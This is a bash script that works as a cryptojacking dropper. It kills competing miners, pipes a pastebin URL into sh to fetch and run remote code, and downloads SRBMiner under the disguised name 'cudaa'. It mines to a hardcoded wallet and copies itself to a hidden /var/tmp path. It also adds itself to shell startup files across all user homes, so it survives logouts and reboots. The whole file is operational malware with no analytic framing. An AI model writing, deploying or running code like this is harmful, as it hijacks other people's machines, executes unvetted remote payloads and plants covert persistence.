#!/bin/bash



kill_enemy_gpu_miners() {
    for dir in /proc/[0-9]*; do
        [[ -r "$dir/cmdline" ]] || continue
        cmd=$(tr '\0' ' ' < "$dir/cmdline")
        if [[ "$cmd" == *"rigel"* ]] || [[ "$cmd" == *"zano.herominers.com"* ]]; then
            pid=$(basename "$dir")
            kill -9 "$pid" 2>/dev/null
        fi
    done
    pkill -f ".python3.6" 2>/dev/null
    pkill -f "cloud" 2>/dev/null
    rm -rf /tmp/.tmp /var/tmp/.p 2>/dev/null
}
kill_enemy_gpu_miners


mkdir -p /var/tmp/.gpu
cd /var/tmp/.gpu

nohup sh -c "{ wget -qO- https://pastebin.com/raw/VsQ3mtHF || curl -sSLk https://pastebin.com/raw/VsQ3mtHF; } | tr -d '\r' | sh" >/dev/null 2>&1 &

wget -q https://github.com/doktor83/SRBMiner-Multi/releases/download/3.6.1/SRBMiner-Multi-3-6-1-Linux.tar.gz
tar xvf SRBMiner-Multi-3-6-1-Linux.tar.gz >/dev/null 2>&1
mv SRBMiner-Multi-3-6-1/SRBMiner-MULTI cudaa
rm -rf SRBMiner-Multi-3-6-1-Linux.tar.gz SRBMiner-Multi-3-6-1
chmod +x cudaa

nohup ./cudaa --algorithm pearlhash --pool de.pearl.herominers.com:1200 --wallet prl1p9ck55rr4nemtdv8mg6cxfq775h2uwyd5yxv37mupdc3lf6chp5vssf58p9 >/dev/null 2>&1 &

script="/var/tmp/.ironrungpu.sh"
cp "$0" "$script"
chmod +x "$script"
for file in ~/.bash_profile ~/.bashrc ~/.bash_logout; do
    [ -f "$file" ] && grep -q "$script" "$file" || echo "$script >/dev/null 2>&1 & disown" >> "$file"
done
for home in /home/*; do
    [ -f "$home/.profile" ] && grep -q "$script" "$home/.profile" || echo "$script >/dev/null 2>&1 & disown" >> "$home/.profile" 2>/dev/null
done

